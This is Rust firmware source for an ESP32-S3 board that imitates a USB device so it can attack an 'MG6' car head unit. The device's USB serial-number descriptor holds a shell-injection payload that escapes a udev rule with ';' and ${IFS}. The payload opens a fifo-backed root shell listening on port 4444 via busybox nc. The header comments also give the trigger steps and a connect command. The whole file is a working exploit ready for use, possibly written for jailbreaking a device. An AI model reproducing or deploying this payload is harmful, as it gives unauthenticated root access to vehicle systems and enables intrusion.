#![no_std]
#![no_main]
#![deny(clippy::mem_forget)]
#![deny(clippy::large_stack_frames)]

//! MG6 C4Q9UH4 USB CDC-ACM injection firmware — ESP32-S3 port.
//!
//! Replicates the Pico `mgrec.uf2` / `S2_4444_等同P1.uf2` USB descriptors:
//!   VID=0x0525  PID=0xA4A7  class=0xEF/0x02/0x01  bcdUSB=0x0200  bcdDevice=0x0100
//!   iManufacturer="MGREC"  iProduct="MGREC Inject"  iSerial=<payload>
//!   CDC-ACM interface pair (comm + data), EP0=64, bulk=64, interrupt=8/16ms
//!
//! The head-unit's udev rule concatenates ID_SERIAL_SHORT into a shell command.
//! The payload breaks out with `;`, runs a fifo-backed root shell on port 4444,
//! and comments out the trailing `dev_path:` with `#`.
//!
//! Trigger: cold-boot the head unit with this device plugged into its USB port.
//! Connect: python -u tools/car_shell.py --ip <HU_IP> "id"

use embassy_executor::Spawner;
use embassy_usb::class::cdc_acm::{CdcAcmClass, State as CdcState};
use embassy_usb::{Builder, Config as UsbConfig, UsbDevice, UsbVersion};
use esp_backtrace as _;
use esp_hal::clock::CpuClock;
use esp_hal::timer::timg::TimerGroup;
use esp_hal::usb::otg::Usb;
use esp_hal::usb::otg::embassy_usb_device::{Config as OtgConfig, Driver as UsbDriver};
use esp_println::println;
use static_cell::{ConstStaticCell, StaticCell};

extern crate alloc;

esp_bootloader_esp_idf::esp_app_desc!();

/// Injection payload — byte-identical to S2_4444_等同P1.uf2 slot @0x10003C80.
/// 94 bytes, no spaces (${IFS} substitutes), starts with `;`, ends with `;#`.
const PAYLOAD: &str = ";mkfifo${IFS}/tmp/f;cat${IFS}/tmp/f|sh|/bin/busybox${IFS}nc${IFS}-l${IFS}-p${IFS}4444>/tmp/f;#";

/// USB descriptors matching the original Pico firmware exactly.
const VID: u16 = 0x0525;
const PID: u16 = 0xA4A7;
const MANUFACTURER: &str = "MGREC";
const PRODUCT: &str = "MGREC Inject";

// Static buffers — all 'static via ConstStaticCell.
static EP_OUT_BUF: ConstStaticCell<[u8; 128]> = ConstStaticCell::new([0; 128]);
static CONFIG_DESC_BUF: ConstStaticCell<[u8; 256]> = ConstStaticCell::new([0; 256]);
static BOS_BUF: ConstStaticCell<[u8; 64]> = ConstStaticCell::new([0; 64]);
static MSOS_BUF: ConstStaticCell<[u8; 64]> = ConstStaticCell::new([0; 64]);
static CTRL_BUF: ConstStaticCell<[u8; 256]> = ConstStaticCell::new([0; 256]);
static CDC_STATE: StaticCell<CdcState<'static>> = StaticCell::new();

#[embassy_executor::task]
async fn usb_task(mut device: UsbDevice<'static, UsbDriver<'static>>) -> ! {
    device.run().await
}

#[allow(clippy::large_stack_frames)]
#[esp_rtos::main]
async fn main(spawner: Spawner) -> ! {
    let config = esp_hal::Config::default().with_cpu_clock(CpuClock::max());
    let p = esp_hal::init(config);

    esp_alloc::heap_allocator!(#[esp_hal::ram(reclaimed)] size: 73744);

    let timg0 = TimerGroup::new(p.TIMG0);
    esp_rtos::start(timg0.timer0, p.FROM_CPU_INTR0);

    println!("[mg6-inject] ESP32-S3 USB CDC-ACM injection firmware");
    println!("[mg6-inject] VID={:04X} PID={:04X}", VID, PID);
    println!("[mg6-inject] payload ({} bytes): {}", PAYLOAD.len(), PAYLOAD);

    // USB OTG full-speed on GPIO19(D-)/GPIO20(D+) — native USB, not CH343 bridge.
    let usb = Usb::new_fs(p.USB_FS, p.GPIO20, p.GPIO19);
    let driver = UsbDriver::new(usb, EP_OUT_BUF.take(), OtgConfig::default());

    // Device configuration — replicate original Pico descriptors exactly.
    let mut usb_config = UsbConfig::new(VID, PID);
    usb_config.bcd_usb = UsbVersion::Two;          // 0x0200
    usb_config.device_release = 0x0100;            // bcdDevice
    usb_config.device_class = 0xEF;                // Miscellaneous (IAD composite)
    usb_config.device_sub_class = 0x02;
    usb_config.device_protocol = 0x01;
    usb_config.max_packet_size_0 = 64;
    usb_config.manufacturer = Some(MANUFACTURER);
    usb_config.product = Some(PRODUCT);
    usb_config.serial_number = Some(PAYLOAD);      // ← injection vector
    usb_config.composite_with_iads = true;
    usb_config.self_powered = false;
    usb_config.max_power = 100;                    // 100 mA (original: 0x32 = 100mA)

    let mut builder = Builder::new(
        driver,
        usb_config,
        CONFIG_DESC_BUF.take(),
        BOS_BUF.take(),
        MSOS_BUF.take(),
        CTRL_BUF.take(),
    );

    // CDC-ACM class: creates IAD + comm interface + data interface + endpoints.
    // This produces the same 75-byte config descriptor as the original firmware.
    let _cdc = CdcAcmClass::new(&mut builder, CDC_STATE.init(CdcState::new()), 64);

    let device = builder.build();

    println!("[mg6-inject] USB device built, starting enumeration...");
    spawner.spawn(usb_task(device).unwrap());

    // Main task: idle. USB runs in its own task.
    loop {
        embassy_time::Timer::after(embassy_time::Duration::from_secs(60)).await;
    }
}
